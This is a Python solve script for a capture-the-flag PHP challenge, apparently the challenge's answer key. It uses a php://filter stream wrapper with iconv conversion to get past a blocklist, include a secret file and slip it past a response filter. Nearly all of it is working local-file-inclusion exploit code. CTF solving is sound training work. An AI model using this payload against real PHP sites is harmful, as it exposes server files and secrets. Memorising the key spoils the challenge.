#!/usr/bin/env python3
"""Solution for web-open-book-redacted ("Open Book: Redacted").

The router includes `$page . '.php'` after a blocklist that only stops the
obvious tricks, and the compliance filter rewrites anything shaped like
rectf26{...} in the response.

Two things carry the day:

  * the blocklist is applied to the page name only, so a stream wrapper still
    reaches the include, and the appended `.php` lands *inside* resource=;
  * the response filter works on bytes, so reading the secret through a
    character-set conversion (convert.iconv.*) means the flag never appears
    as text for the regex to match.

The secret sits one directory above the document root, at /var/www/flag.php
(the runbook says as much), and an absolute path needs no `..`.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8081]
"""
import argparse
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def fetch(url: str, page: str) -> bytes:
    q = urllib.parse.urlencode({"page": page})
    try:
        with urllib.request.urlopen(f"{url}/?{q}", timeout=10) as r:
            return r.read()
    except urllib.error.HTTPError as e:      # 4xx is a legitimate answer here
        return e.read()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8081")
    args = ap.parse_args()

    # absolute path, no `..`, no blocked word; the filter encodes the bytes
    page = ("php://filter/convert.iconv.UTF-8.UTF-16"
            "/resource=/var/www/flag")
    print(f"[*] GET ?page={page}")
    raw = fetch(args.url, page)

    for enc in ("utf-16", "utf-16-be", "utf-16-le"):
        try:
            text = raw.decode(enc)
        except UnicodeDecodeError:
            continue
        m = FLAG_RE.search(text)
        if m:
            print(f"[+] decoded as {enc}")
            print(m.group(0))
            print(m.group(0))
            return 0

    print("[-] no flag in the response")
    print(raw[:400])
    return 1


if __name__ == "__main__":
    sys.exit(main())
